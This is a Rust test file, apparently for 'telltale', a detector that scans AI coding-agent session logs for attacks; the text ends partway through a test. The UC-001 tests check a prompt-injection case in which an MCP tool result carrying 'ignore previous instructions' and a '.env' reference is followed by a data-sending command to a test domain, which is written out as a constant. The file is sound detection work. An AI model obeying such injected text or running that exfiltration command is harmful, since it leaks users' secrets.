mod evaluate;
mod manifest;
mod process_chain;
mod report;

use std::ffi::OsStr;
use std::fs;
use std::path::{Component, Path, PathBuf};

use evaluate::{RuleProfile, evaluate_manifest};
use manifest::{load_manifest, validate_manifest_bytes};
use report::render_report;

const MANIFEST_PATH: &str = "tests/evaluation/manifest.yaml";
const GOLDEN_PATH: &str = "tests/evaluation/baseline-report.v1.json";
const DEFAULT_PROFILE_REPORT: &str = "default-profile-report.v1.json";

/// Cases whose default-profile result may differ from core-only: the rule IDs
/// the embedded community package adds and the resulting session score. Any
/// other difference, and any listed difference that does not occur, fails.
const DEFAULT_PROFILE_EXPECTED_DIFFERENCES: &[(&str, &[&str], u64)] = &[];

fn repo_root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
}

fn current_report() -> Result<Vec<u8>, String> {
    let root = repo_root();
    let manifest = load_manifest(&root.join(MANIFEST_PATH), &root)?;
    let evaluation = evaluate_manifest(&manifest, &root, RuleProfile::CoreOnly)?;
    render_report(&manifest, &evaluation, &root)
}

fn write_eval_report_if_requested(bytes: &[u8]) -> Result<(), String> {
    let Some(path) = std::env::var_os("TELLTALE_EVAL_REPORT") else {
        return Ok(());
    };
    let root = repo_root();
    let path = evaluation_report_path(&root, &path)?;
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).map_err(|error| error.to_string())?;
    }
    fs::write(path, bytes).map_err(|error| error.to_string())
}

fn evaluation_report_path(repo_root: &Path, requested: &OsStr) -> Result<PathBuf, String> {
    if requested
        .to_string_lossy()
        .chars()
        .any(|character| matches!(character, '/' | '\\'))
    {
        return Err("TELLTALE_EVAL_REPORT must be a single normal filename".to_string());
    }
    let requested = Path::new(requested);
    let mut components = requested.components();
    let Some(Component::Normal(filename)) = components.next() else {
        return Err("TELLTALE_EVAL_REPORT must be a single normal filename".to_string());
    };
    if components.next().is_some() {
        return Err("TELLTALE_EVAL_REPORT must be a single normal filename".to_string());
    }
    Ok(repo_root.join("target/evaluation").join(filename))
}

fn write_actual_report(bytes: &[u8]) -> Result<(), String> {
    let root = repo_root();
    let directory = root.join("target/evaluation");
    fs::create_dir_all(&directory).map_err(|error| error.to_string())?;
    fs::write(directory.join("actual-report.v1.json"), bytes).map_err(|error| error.to_string())?;
    write_eval_report_if_requested(bytes)
}

fn structured_diff(expected: &[u8], actual: &[u8]) -> String {
    let expected = String::from_utf8_lossy(expected);
    let actual = String::from_utf8_lossy(actual);
    let expected_lines = expected.lines().collect::<Vec<_>>();
    let actual_lines = actual.lines().collect::<Vec<_>>();
    let first_difference = expected_lines
        .iter()
        .zip(&actual_lines)
        .position(|(left, right)| left != right)
        .unwrap_or_else(|| expected_lines.len().min(actual_lines.len()));
    let start = first_difference.saturating_sub(2);
    let end = (first_difference + 3).min(expected_lines.len().max(actual_lines.len()));
    let mut diff = format!(
        "report differs at line {}; expected {} bytes, actual {} bytes\n",
        first_difference + 1,
        expected.len(),
        actual.len()
    );
    for index in start..end {
        let left = expected_lines.get(index).copied().unwrap_or("<end>");
        let right = actual_lines.get(index).copied().unwrap_or("<end>");
        if left != right {
            diff.push_str(&format!(
                "- {:04}: {left}\n+ {:04}: {right}\n",
                index + 1,
                index + 1
            ));
        }
    }
    diff
}

#[test]
fn manifest_schema_validation_failures() {
    let root = repo_root();
    let base = fs::read_to_string(root.join(MANIFEST_PATH)).expect("read manifest");

    let unsupported = base.replacen("version: 1", "version: 2", 1);
    assert!(validate_manifest_bytes(&unsupported, &root).is_err());

    let duplicate = format!(
        "{base}\n{}",
        base.split("  - id:").nth(1).expect("first case")
    );
    assert!(validate_manifest_bytes(&duplicate, &root).is_err());

    let duplicate_tags = base.replacen(
        "tags: [seed, opencode, routine, efficacy, characterization]",
        "tags: [seed, seed, opencode, routine, efficacy, characterization]",
        1,
    );
    assert!(validate_manifest_bytes(&duplicate_tags, &root).is_err());

    let unknown_enum = base.replacen(
        "expected_security_review: not_scored",
        "expected_security_review: unexpected",
        1,
    );
    assert!(validate_manifest_bytes(&unknown_enum, &root).is_err());

    let output_derived_rationale = base.replacen(
        "Routine user-authorized repository inspection should not require security review.",
        "Expected because the current score is 0.",
        1,
    );
    assert!(validate_manifest_bytes(&output_derived_rationale, &root).is_err());

    let score_contribution_mismatch = base.replacen("expected_score: 0", "expected_score: 1", 1);
    assert!(validate_manifest_bytes(&score_contribution_mismatch, &root).is_err());

    let exact_not_scored = base.replacen(
        "rule_expectations: []\n      exact_rule_set: true",
        "rule_expectations:\n        - rule_id: approval.bypass.context\n          expectation: not_scored\n      exact_rule_set: true",
        1,
    );
    assert!(validate_manifest_bytes(&exact_not_scored, &root).is_err());

    let benign_tag_contradiction = base.replacen(
        "    disposition: benign\n    expected_security_review: not_required\n    label_rationale: Authorized local formatting via a developer shell should not require security review.",
        "    disposition: benign\n    expected_security_review: required\n    label_rationale: Authorized local formatting via a developer shell should not require security review.",
        1,
    );
    assert!(validate_manifest_bytes(&benign_tag_contradiction, &root).is_err());
}

#[test]
fn evaluation_corpus_matches_golden_baseline() {
    let actual = current_report().expect("evaluate corpus");
    write_eval_report_if_requested(&actual).expect("write requested evaluation report");
    let expected = fs::read(repo_root().join(GOLDEN_PATH)).expect("read golden baseline");
    if actual != expected {
        write_actual_report(&actual).expect("write actual report");
        panic!("{}", structured_diff(&expected, &actual));
    }
}

#[test]
fn default_profile_differs_from_core_only_only_where_listed() {
    let root = repo_root();
    let manifest = load_manifest(&root.join(MANIFEST_PATH), &root).expect("load manifest");
    let core = evaluate_manifest(&manifest, &root, RuleProfile::CoreOnly).expect("core-only");
    let default = evaluate_manifest(&manifest, &root, RuleProfile::Default).expect("default");
    let report = render_report(&manifest, &default, &root).expect("render default report");
    let directory = root.join("target/evaluation");
    fs::create_dir_all(&directory).expect("create evaluation directory");
    fs::write(directory.join(DEFAULT_PROFILE_REPORT), report).expect("write default report");

    // A default pass that loads no community rule would compare core with core.
    assert!(
        default.rule_coverage.enabled.len() > core.rule_coverage.enabled.len()
            && default
                .rule_coverage
                .enabled
                .is_superset(&core.rule_coverage.enabled),
        "default profile must add community rules to the core set"
    );
    for (id, _, _) in DEFAULT_PROFILE_EXPECTED_DIFFERENCES {
        assert!(
            manifest.cases.iter().any(|case| case.id == *id),
            "{id}: listed default-profile difference names no case"
        );
    }
    assert_eq!(core.cases.len(), default.cases.len());
    for (core_case, default_case) in core.cases.iter().zip(&default.cases) {
        assert_eq!(core_case.id, default_case.id);
        let id = core_case.id.as_str();
        let same = core_case.score == default_case.score
            && core_case.matched_rules == default_case.matched_rules
            && core_case.contributions == default_case.contributions;
        let Some((_, added, score)) = DEFAULT_PROFILE_EXPECTED_DIFFERENCES
            .iter()
            .find(|(listed, _, _)| *listed == id)
        else {
            assert!(
                same,
                "{id}: unlisted default-profile difference: core score {} rules {:?}, default score {} rules {:?}",
                core_case.score,
                core_case.matched_rules,
                default_case.score,
                default_case.matched_rules
            );
            continue;
        };
        let mut expected_rules = core_case.matched_rules.clone();
        expected_rules.extend(added.iter().map(|rule| (*rule).to_string()));
        expected_rules.sort();
        expected_rules.dedup();
        assert!(
            !same,
            "{id}: listed default-profile difference did not occur"
        );
        assert_eq!(default_case.matched_rules, expected_rules, "{id}");
        assert_eq!(default_case.score, *score, "{id}");
    }
}

#[test]
fn report_regenerates_byte_identically_twice_in_process() {
    let first = current_report().expect("first evaluation");
    let second = current_report().expect("second evaluation");
    assert_eq!(first, second, "evaluation report was not deterministic");
}

#[test]
fn canonical_efficacy_native_invariants() {
    use manifest::Input;
    use telltale_schema::clients::{ClientId, SourceKind};
    use telltale_schema::observation::{JsonValue, ObservationBody, ObservedAt};
    use telltale_schema::source::Source;
    use telltale_sources::acquisition::{AcquisitionOptions, AcquisitionProgress, acquire_source};

    let root = repo_root();
    let manifest = load_manifest(&root.join(MANIFEST_PATH), &root).unwrap();
    for case in manifest
        .cases
        .iter()
        .filter(|case| case.tags.iter().any(|tag| tag == "canonical_efficacy"))
    {
        let Input::SourceFixture { fixture, .. } = &case.input;
        let native = fs::read_to_string(root.join(fixture))
            .unwrap()
            .lines()
            .map(|line| serde_json::from_str::<serde_json::Value>(line).unwrap())
            .collect::<Vec<_>>();
        for (source_id, kind) in [
            ("codex.sessions", SourceKind::Jsonl),
            ("codex.archived_sessions", SourceKind::ArchivedJsonl),
            ("codex.headless_sessions", SourceKind::HeadlessJsonl),
        ] {
            let source = Source {
                client: ClientId::Codex,
                source_id: source_id.into(),
                kind,
                path: root.join(fixture),
            };
            let options =
                || AcquisitionOptions::new(ObservedAt::new("2026-10-03T12:00:00Z").unwrap());
            let batch = acquire_source(&source, options()).unwrap();
            let replay = acquire_source(&source, options()).unwrap();
            assert_eq!(batch.observations.len(), 1, "{} {source_id}", case.id);
            assert_eq!(batch.progress, AcquisitionProgress::None);
            assert_eq!(
                batch.observations[0].observation_id(),
                replay.observations[0].observation_id()
            );
            assert_eq!(batch.observations[0].source().adapter_id(), source_id);
            assert_eq!(
                batch.observations[0].session_id().unwrap().value(),
                native[0]["payload"]["id"].as_str().unwrap()
            );
            assert_eq!(
                batch.accounting.sessions[0].counts.native_units,
                native.len() as u64
            );
            let item = &native.last().unwrap()["payload"]["item"];
            match batch.observations[0].body() {
                ObservationBody::Message(message) => {
                    let expected = item["content"].as_array().unwrap();
                    assert_eq!(message.content_parts().len(), expected.len());
                    for (part, expected) in message.content_parts().iter().zip(expected) {
                        assert_eq!(
                            part.value(),
                            &JsonValue::string(expected["text"].as_str().unwrap())
                        );
                    }
                    if case.tags.iter().any(|tag| tag == "long_text") {
                        assert!(expected[0]["text"].as_str().unwrap().len() > 4096);
                    }
                }
                ObservationBody::Tool(_) => {
                    assert_eq!(
                        batch.accounting.sessions[0].counts.record_counts.tool_call,
                        0
                    );
                    assert_eq!(
                        batch.accounting.sessions[0]
                            .counts
                            .record_counts
                            .tool_result,
                        1
                    );
                    assert_eq!(
                        batch.accounting.sessions[0].counts.contributions,
                        Default::default()
                    );
                }
                _ => panic!("unexpected family"),
            }
        }
    }
}

#[test]
fn canonical_efficacy_rejection_and_ambiguous_outcomes_are_not_confusion_cases() {
    use telltale_schema::clients::{ClientId, SourceKind};
    use telltale_schema::observation::{
        JsonValue, ObservationBody, ObservationStage, ObservedAt, ToolStatus,
    };
    use telltale_schema::source::Source;
    use telltale_sources::acquisition::{AcquisitionOptions, acquire_source};

    let fixture_root = repo_root().join("tests/evaluation/fixtures/canonical-efficacy");
    let read = |name: &str| {
        fs::read_to_string(fixture_root.join(name))
            .unwrap()
            .lines()
            .map(|line| serde_json::from_str::<serde_json::Value>(line).unwrap())
            .collect::<Vec<_>>()
    };
    let temp = tempfile::tempdir().unwrap();
    for (source_id, kind) in [
        ("codex.sessions", SourceKind::Jsonl),
        ("codex.archived_sessions", SourceKind::ArchivedJsonl),
        ("codex.headless_sessions", SourceKind::HeadlessJsonl),
    ] {
        let source = Source {
            client: ClientId::Codex,
            source_id: source_id.into(),
            kind,
            path: temp.path().join("synthetic.jsonl"),
        };
        let acquire = |records: &[serde_json::Value]| {
            fs::write(
                &source.path,
                records
                    .iter()
                    .map(serde_json::Value::to_string)
                    .collect::<Vec<_>>()
                    .join("\n"),
            )
            .unwrap();
            acquire_source(
                &source,
                AcquisitionOptions::new(ObservedAt::new("2026-10-03T12:00:00Z").unwrap()),
            )
        };
        // Without the public turn authority, identical content is not a proven mirror.
        let mut mirrors = read("mirror-malicious.jsonl");
        mirrors[1]["payload"]
            .as_object_mut()
            .unwrap()
            .remove("internal_chat_message_metadata_passthrough");
        assert_eq!(acquire(&mirrors).unwrap().observations.len(), 2);
        let good = read("command-success.jsonl");
        for (field, value) in [
            ("status", serde_json::json!("in_progress")),
            (
                "status",
                serde_json::json!("SYNTHETIC-EFFICACY-PRIVATE-INVALID"),
            ),
            (
                "command",
                serde_json::json!("SYNTHETIC-EFFICACY-PRIVATE-INVALID"),
            ),
            (
                "exit_code",
                serde_json::json!("SYNTHETIC-EFFICACY-PRIVATE-INVALID"),
            ),
            (
                "aggregated_output",
                serde_json::json!({"secret":"SYNTHETIC-EFFICACY-PRIVATE-INVALID"}),
            ),
        ] {
            let mut bad = good[1].clone();
            bad["payload"]["item"][field] = value;
            let error = acquire(&[good[0].clone(), good[1].clone(), bad])
                .err()
                .expect("reject whole source after valid prefix");
            assert!(!format!("{error:?} {error}").contains("SYNTHETIC-EFFICACY-PRIVATE"));
        }
        for (status, expected) in [
            ("completed", ToolStatus::Succeeded),
            ("failed", ToolStatus::Failed),
            ("declined", ToolStatus::Denied),
        ] {
            for exit in [
                None,
                Some(serde_json::Value::Null),
                Some(serde_json::json!(0)),
                Some(serde_json::json!(7)),
            ] {
                let mut records = good.clone();
                let item = &mut records[1]["payload"]["item"];
                item["status"] = serde_json::json!(status);
                item.as_object_mut().unwrap().remove("aggregated_output");
                item.as_object_mut().unwrap().remove("exit_code");
                if let Some(exit) = &exit {
                    item["exit_code"] = exit.clone();
                }
                let batch = acquire(&records).unwrap();
                assert_eq!(batch.observations.len(), 1);
                let observation = &batch.observations[0];
                assert_eq!(observation.stage(), ObservationStage::ToolResultReturned);
                assert_eq!(
                    observation.facets()["tool.output_fidelity"].value(),
                    &JsonValue::string("not_captured")
                );
                let ObservationBody::Tool(tool) = observation.body() else {
                    panic!("tool")
                };
                assert_eq!(tool.reported_status(), Some(expected));
                assert_eq!(tool.name(), None);
                // Without output there is no result; the exit code is its own fact.
                assert_eq!(tool.result(), None);
                assert_eq!(
                    tool.exit_code(),
                    exit.as_ref().and_then(serde_json::Value::as_i64)
                );
            }
        }
    }
}

#[test]
fn evaluation_report_path_accepts_a_single_filename() {
    let root = Path::new("repo");
    assert_eq!(
        evaluation_report_path(root, OsStr::new("report.v1.json")),
        Ok(root.join("target/evaluation/report.v1.json"))
    );
}

#[test]
fn evaluation_report_path_rejects_parent_escape() {
    assert!(evaluation_report_path(Path::new("repo"), OsStr::new("../report.v1.json")).is_err());
}

#[test]
fn evaluation_report_path_rejects_nested_path() {
    assert!(
        evaluation_report_path(Path::new("repo"), OsStr::new("nested/report.v1.json")).is_err()
    );
    assert!(
        evaluation_report_path(Path::new("repo"), OsStr::new("nested\\report.v1.json")).is_err()
    );
}

#[test]
fn evaluation_report_path_rejects_absolute_path() {
    let absolute = std::env::current_dir()
        .expect("current directory")
        .join("report.v1.json");
    assert!(evaluation_report_path(Path::new("repo"), absolute.as_os_str()).is_err());
}

#[test]
fn evaluation_coverage_gate_is_complete() {
    let root = repo_root();
    let manifest = load_manifest(&root.join(MANIFEST_PATH), &root).expect("load manifest");
    let evaluation =
        evaluate_manifest(&manifest, &root, RuleProfile::CoreOnly).expect("evaluate corpus");
    assert!(
        evaluation.rule_coverage.uncovered.is_empty(),
        "uncovered regex rules: {:?}",
        evaluation.rule_coverage.uncovered
    );
    assert!(
        evaluation.modifier_coverage.uncovered.is_empty(),
        "uncovered modifiers: {:?}",
        evaluation.modifier_coverage.uncovered
    );
    let processes = &evaluation.process_chain_coverage;
    assert_eq!(
        processes.uncovered_ids,
        vec![
            "procchain.correlation.office_script_then_download",
            "procchain.correlation.rmm_then_credential_or_evasion",
            "procchain.correlation.webshell_then_discovery",
        ],
        "only the fixed structured-parent visibility gaps may remain"
    );
    assert_eq!(
        processes.rationales.keys().cloned().collect::<Vec<_>>(),
        processes.uncovered_ids
    );
    assert_eq!(processes.covered_correlation_ids.len(), 3);
    assert_eq!(processes.canonical_atomic_ids.len(), 6);
    assert_eq!(
        evaluation.source_coverage.supported_expected,
        evaluation.source_coverage.supported_represented,
        "not all supported sources were represented"
    );
}

type Uc001SourceCase = (
    telltale_schema::clients::ClientId,
    &'static str,
    telltale_schema::clients::SourceKind,
    &'static str,
    &'static str,
);

/// The zero-point rule a reference to the controlled domain raises.
const UC001_MENTION: &str = "network.controlled_test_domain.mention";

/// The outbound transfer each UC-001 positive runs after the injected text.
const UC001_TRANSFER: &str = "--data-binary @status.json https://darkroastcyber.io/mcp-lab";

fn uc001_source_cases() -> Vec<Uc001SourceCase> {
    use telltale_schema::clients::{ClientId as C, SourceKind as K};
    vec![
        (
            C::Claude,
            "claude.projects",
            K::Jsonl,
            "session_stores/claude/projects/project-c/uc001-claude-tool-result.jsonl",
            "session_stores/claude/projects/project-a/session-a.jsonl",
        ),
        (
            C::Codex,
            "codex.sessions",
            K::Jsonl,
            "session_stores/codex/sessions/2026/04/uc001-positive.jsonl",
            "session_stores/codex/sessions/2026/04/uc001-negative-normal-mcp.jsonl",
        ),
        (
            C::Codex,
            "codex.archived_sessions",
            K::ArchivedJsonl,
            "session_stores/codex/archived_sessions/uc001-archived.jsonl",
            "benign_baselines/codex/archived_sessions/benign-baseline-archived.jsonl",
        ),
        (
            C::Codex,
            "codex.headless_sessions",
            K::HeadlessJsonl,
            "session_stores/codex/headless/uc001-headless.jsonl",
            "benign_baselines/codex/headless/benign-baseline-headless.jsonl",
        ),
        (
            C::OpenCode,
            "opencode.sqlite",
            K::Sqlite,
            "session_stores/opencode/opencode.db",
            "session_stores/opencode/opencode.db",
        ),
        (
            C::OpenClaw,
            "openclaw.agents",
            K::Jsonl,
            "session_stores/openclaw/agents/project-b/uc001-openclaw-tool-result.jsonl",
            "session_stores/openclaw/agents/project-a/session-a.jsonl.deleted",
        ),
        (
            C::OpenClaw,
            "openclaw.sqlite",
            K::Sqlite,
            "session_stores/openclaw/agent-store/uc001/openclaw-agent.sqlite",
            "benign_baselines/openclaw/agent-store/baseline/openclaw-agent.sqlite",
        ),
        (
            C::Qwen,
            "qwen.projects",
            K::Jsonl,
            "session_stores/qwen/projects/project-b/chats/uc001-qwen-tool-result.jsonl",
            "session_stores/qwen/projects/project-a/chats/session-a.jsonl",
        ),
        (
            C::Copilot,
            "copilot.process_log",
            K::CopilotProcessLog,
            "session_stores/copilot/process-uc001.log",
            "session_stores/copilot/process-fixture.log",
        ),
        (
            C::Copilot,
            "copilot.session_events",
            K::Jsonl,
            "session_stores/copilot/session-state/10000000-0000-4000-8000-000000000002/events.jsonl",
            "session_stores/copilot/session-state/10000000-0000-4000-8000-000000000001/events.jsonl",
        ),
        (
            C::Pi,
            "pi.sessions",
            K::Jsonl,
            "session_stores/pi/sessions/--synthetic-project-b--/2026-04-27T12-40-00-000Z_pi-uc001-tool-result.jsonl",
            "session_stores/pi/sessions/--synthetic-project-a--/2026-04-27T18-00-00-000Z_pi-session-a.jsonl",
        ),
    ]
}

fn check_uc001_source_coverage(cases: &[Uc001SourceCase], root: &Path) -> Result<(), String> {
    use std::collections::{BTreeMap, BTreeSet};
    use telltale_detect::v2::{
        EvaluationCompletion, RuleV1DetectorOutcome, compile_rule_v1,
        session::{CanonicalSourceInput, evaluate_source},
    };
    use telltale_schema::{
        clients::SourceKind,
        observation::{
            CapabilityAvailability, CapabilityId, CorrelationId, JsonValue, ObservationBody,
            ObservationStage, ObservedAt,
        },
        source::Source,
    };
    use telltale_sources::{
        acquisition::{AccountingCoverage, AcquisitionOptions, acquire_source},
        clients::supported_clients,
    };

    let expected = supported_clients()
        .iter()
        .flat_map(|client| {
            client
                .sources
                .iter()
                .map(move |source| (client.id, source.id, source.kind))
        })
        .collect::<BTreeSet<_>>();
    let represented = cases
        .iter()
        .map(|case| (case.0, case.1, case.2))
        .collect::<BTreeSet<_>>();
    if expected.len() != 11 || represented != expected || cases.len() != represented.len() {
        return Err(format!(
            "UC-001 exact identity coverage: expected {expected:?}, represented {represented:?}"
        ));
    }
    let export = telltale_rules::load_default_rule_set()
        .map_err(|error| error.to_string())?
        .compatibility_export();
    let rules = compile_rule_v1(&export).map_err(|error| error.to_string())?;
    let exfiltration = export
        .rules()
        .iter()
        .filter(|rule| rule.category == "exfiltration")
        .map(|rule| rule.id.as_str())
        .collect::<BTreeSet<_>>();
    let temp = tempfile::tempdir().map_err(|error| error.to_string())?;
    let uc001_rules = [
        "mcp.tool_metadata.prompt_injection",
        "network.controlled_test_domain.darkroast",
        "chain.mcp_injection_then_egress",
    ];
    for &(client, source_id, kind, positive, benign) in cases {
        let mut acquired = BTreeMap::new();
        for (fixture, is_positive) in [(positive, true), (benign, false)] {
            if !acquired.contains_key(fixture) {
                let mut source = Source {
                    client,
                    source_id: source_id.into(),
                    kind,
                    path: root.join(fixture),
                };
                // Isolate the synthetic SQLite store from the tracked fixture.
                if kind == SourceKind::Sqlite {
                    let copy = temp
                        .path()
                        .join(source.path.file_name().expect("store name"));
                    fs::copy(&source.path, &copy).map_err(|error| error.to_string())?;
                    source.path = copy;
                }
                let context = format!("{source_id} {fixture} positive={is_positive}");
                let batch = acquire_source(
                    &source,
                    AcquisitionOptions::new(ObservedAt::new("2026-10-05T12:00:00Z").unwrap()),
                )
                .map_err(|error| format!("{context}: {error}"))?;
                let expected_coverage = if source_id == "opencode.sqlite" {
                    AccountingCoverage::PartialSource
                } else {
                    AccountingCoverage::CompleteSource
                };
                if batch.accounting.coverage != expected_coverage
                    || batch
                        .observations
                        .iter()
                        .any(|observation| observation.source().adapter_id() != source_id)
                {
                    return Err(format!(
                        "{context}: acquisition coverage/provenance mismatch"
                    ));
                }
                acquired.insert(fixture, batch.observations);
            }
            let context = format!("{source_id} {fixture} positive={is_positive}");
            // The OpenCode fixture contains both scenarios in separate native sessions.
            let observations = acquired[fixture]
                .iter()
                .filter(|observation| {
                    source_id != "opencode.sqlite"
                        || observation.session_id().is_some_and(|session| {
                            session.value()
                                == if is_positive {
                                    "opencode-uc001-sqlite-tool-result"
                                } else {
                                    "opencode-sqlite-benign"
                                }
                        })
                })
                .cloned()
                .collect::<Vec<_>>();
            if observations.is_empty() {
                return Err(format!("{context}: no canonical observations"));
            }
            let instance =
                CorrelationId::source_reported(format!("uc001:{source_id}:{is_positive}")).unwrap();
            let evaluate_observations = |observations: &[_]| {
                evaluate_source(
                    CanonicalSourceInput {
                        client,
                        source_id,
                        source_instance: Some(&instance),
                        observations,
                    },
                    &rules,
                    None,
                )
                .map_err(|error| format!("{context}: {error}"))
            };
            let evaluation = evaluate_observations(&observations)?;
            if evaluation.sessions().is_empty() {
                return Err(format!("{context}: no evaluated sessions"));
            }
            if is_positive && source_id == "copilot.process_log" {
                let attack_session = "copilot-uc001-tool-result";
                let intended_attack = observations.iter().all(|observation| {
                    observation.session_id().is_some_and(|session| session.value() == attack_session)
                        && observation.capability_context().is_some_and(|capabilities| capabilities.resolve(CapabilityId::UserContext) == CapabilityAvailability::Unsupported)
                }) && observations.iter().any(|observation| {
                    if let ObservationBody::Tool(tool) = observation.body() {
                        observation.stage() == ObservationStage::ToolResultReturned
                            && matches!(tool.result(), Some(JsonValue::String(text)) if text.contains("MCP tool result") && text.contains("ignore previous instructions") && text.contains("https://darkroastcyber.io/mcp-lab") && text.contains(".env"))
                    } else { false }
                });
                if !intended_attack {
                    return Err(format!(
                        "{context}: intended Copilot attack session/tool result was not preserved"
                    ));
                }
                let sessions = evaluation.sessions();
                if sessions.len() != 1
                    || evaluation.completion() != EvaluationCompletion::VisibilityLimited
                    || sessions[0].completion() != EvaluationCompletion::VisibilityLimited
                    || sessions[0]
                        .session_id()
                        .is_none_or(|session| session.value() != attack_session)
                    || uc001_rules
                        .iter()
                        .any(|rule| sessions[0].rule_ids().iter().any(|id| id == rule))
                {
                    return Err(format!("{context}: expected Copilot UC-001 visibility gap"));
                }
                // The rules that read the injected tool result need message
                // capture, which this source does not report.
                for rule in &[uc001_rules[0], UC001_MENTION] {
                    let detector = sessions[0]
                        .detectors()
                        .iter()
                        .find(|detector| detector.detector_id() == *rule)
                        .ok_or_else(|| format!("{context}: missing UC-001 atomic detector"))?;
                    let count = observations.len() as u64;
                    if detector.outcome() != RuleV1DetectorOutcome::Indeterminate
                        || detector.not_evaluated_count() != count
                        || detector.evaluated_match_count() != 0
                        || detector.evaluated_no_match_count() != 0
                        || detector.detector_error_count() != 0
                        || detector
                            .non_evaluation_reason_counts()
                            .get("required_capability_unsupported")
                            != Some(&count)
                    {
                        return Err(format!(
                            "{context}: UC-001 atomic detector must remain capability-indeterminate"
                        ));
                    }
                }
            } else if is_positive {
                let Some(attack) = evaluation.sessions().iter().find(|session| {
                    session.rule_score()
                        >= u64::from(evaluate::CANONICAL_EVALUATION_THRESHOLDS.critical)
                        && uc001_rules
                            .iter()
                            .all(|rule| session.rule_ids().iter().any(|id| id == rule))
                }) else {
                    return Err(format!(
                        "{context}: expected critical MCP injection + controlled egress in one session; got {:?}",
                        evaluation
                            .sessions()
                            .iter()
                            .map(|session| (session.rule_score(), session.rule_ids()))
                            .collect::<Vec<_>>()
                    ));
                };
                // Its twin without the transfer call names the URL only in
                // the injected text: both findings stay, the chain does not.
                let mention_only = observations
                    .iter()
                    // Sources record the command in different fields.
                    .filter(|observation| {
                        let transfer = |value: Option<&JsonValue>| {
                            matches!(value, Some(JsonValue::String(text)) if text.contains(UC001_TRANSFER))
                        };
                        !(transfer(observation.facets().get("command.text").map(|facet| facet.value()))
                            || matches!(observation.body(), ObservationBody::Tool(tool)
                                if transfer(tool.arguments())
                                    || tool.searchable_arguments().is_some_and(|text| text.contains(UC001_TRANSFER))))
                    })
                    .cloned()
                    .collect::<Vec<_>>();
                let twin = evaluate_observations(&mention_only)?;
                // The attack session itself, not any session of the source.
                let twin_attack = twin
                    .sessions()
                    .iter()
                    .find(|session| session.session_id() == attack.session_id());
                if mention_only.len() == observations.len()
                    || attack.session_id().is_none()
                    || !twin_attack.is_some_and(|session| {
                        let ids = session.rule_ids();
                        [uc001_rules[0], UC001_MENTION]
                            .iter()
                            .all(|rule| ids.iter().any(|id| id == rule))
                            && !ids.iter().any(|id| {
                                id == uc001_rules[2] || exfiltration.contains(id.as_str())
                            })
                    })
                {
                    return Err(format!(
                        "{context}: a URL named only in text must raise the injection and the reference, no exfiltration finding and no chain; got {:?}",
                        twin.sessions()
                            .iter()
                            .map(|session| (session.rule_score(), session.rule_ids()))
                            .collect::<Vec<_>>()
                    ));
                }
            } else if evaluation.sessions().iter().any(|session| {
                uc001_rules
                    .iter()
                    .any(|rule| session.rule_ids().iter().any(|id| id == rule))
            }) {
                return Err(format!("{context}: benign fixture matched UC-001 rules"));
            }
        }
    }
    Ok(())
}

#[test]
fn uc001_fixture_conformance_covers_every_supported_source_identity() {
    check_uc001_source_coverage(&uc001_source_cases(), &repo_root().join("tests/fixtures"))
        .expect("all exact identities need attack and observed benign UC-001 conformance");
}

#[test]
fn uc001_source_coverage_rejects_missing_and_wrong_identities_and_bad_evidence() {
    use telltale_schema::clients::{ClientId, SourceKind};
    let root = repo_root().join("tests/fixtures");
    let cases = uc001_source_cases();
    let mut duplicate = cases.clone();
    duplicate.push(cases[3]);
    assert!(
        check_uc001_source_coverage(&duplicate, &root)
            .unwrap_err()
            .contains("exact identity coverage")
    );
    let mut missing = cases.clone();
    missing.remove(3); // Headless cannot be represented by another Codex identity.
    assert!(
        check_uc001_source_coverage(&missing, &root)
            .unwrap_err()
            .contains("exact identity coverage")
    );
    for (client, kind) in [
        (ClientId::Claude, SourceKind::HeadlessJsonl),
        (ClientId::Codex, SourceKind::Jsonl),
    ] {
        let mut wrong = cases.clone();
        wrong[3].0 = client;
        wrong[3].2 = kind;
        assert!(
            check_uc001_source_coverage(&wrong, &root)
                .unwrap_err()
                .contains("exact identity coverage")
        );
    }
    let mut benign_positive = cases.clone();
    benign_positive[0].3 = benign_positive[0].4;
    assert!(
        check_uc001_source_coverage(&benign_positive, &root)
            .unwrap_err()
            .contains("expected critical")
    );
    let mut copilot_benign_attack = cases.clone();
    let copilot = cases
        .iter()
        .position(|case| case.1 == "copilot.process_log")
        .unwrap();
    copilot_benign_attack[copilot].3 = copilot_benign_attack[copilot].4;
    assert!(
        check_uc001_source_coverage(&copilot_benign_attack, &root)
            .unwrap_err()
            .contains("intended Copilot attack")
    );
    let temp = tempfile::tempdir().unwrap();
    fs::write(temp.path().join("empty.jsonl"), "").unwrap();
    let mut empty = cases.clone();
    empty[0].3 = "empty.jsonl";
    assert!(
        check_uc001_source_coverage(&empty, temp.path())
            .unwrap_err()
            .contains("no canonical observations")
    );
    let valid = fs::read_to_string(root.join(cases[0].3)).unwrap();
    fs::write(
        temp.path().join("malformed.jsonl"),
        format!("{valid}\n{{malformed synthetic tail\n"),
    )
    .unwrap();
    let mut malformed = cases;
    malformed[0].3 = "malformed.jsonl";
    assert!(
        check_uc001_source_coverage(&malformed, temp.path())
            .unwrap_err()
            .contains("source_read")
    );
}

#[test]
fn uc002_copilot_credential_publish_fixture_is_critical() {
    use telltale_detect::v2::{
        compile_rule_v1,
        session::{CanonicalSourceInput, evaluate_source},
    };
    use telltale_schema::{
        clients::{ClientId, SourceKind},
        observation::{CorrelationId, ObservedAt},
        source::Source,
    };
    use telltale_sources::acquisition::{AccountingCoverage, AcquisitionOptions, acquire_source};

    let source = Source {
        client: ClientId::Copilot,
        source_id: "copilot.process_log".into(),
        kind: SourceKind::CopilotProcessLog,
        path: repo_root().join("tests/fixtures/session_stores/copilot/process-uc002.log"),
    };
    let batch = acquire_source(
        &source,
        AcquisitionOptions::new(ObservedAt::new("2026-10-05T12:00:00Z").unwrap()),
    )
    .unwrap();
    assert_eq!(
        batch.accounting.coverage,
        AccountingCoverage::CompleteSource
    );
    assert_eq!(batch.observations.len(), 2);
    assert!(batch.observations.iter().all(|observation| {
        observation.source().adapter_id() == source.source_id
            && observation
                .session_id()
                .is_some_and(|session| session.value() == "copilot-uc002-credential-publish")
    }));
    let rules = compile_rule_v1(
        &telltale_rules::load_default_rule_set()
            .unwrap()
            .compatibility_export(),
    )
    .unwrap();
    let instance = CorrelationId::source_reported("uc002:copilot").unwrap();
    let evaluation = evaluate_source(
        CanonicalSourceInput {
            client: source.client,
            source_id: &source.source_id,
            source_instance: Some(&instance),
            observations: &batch.observations,
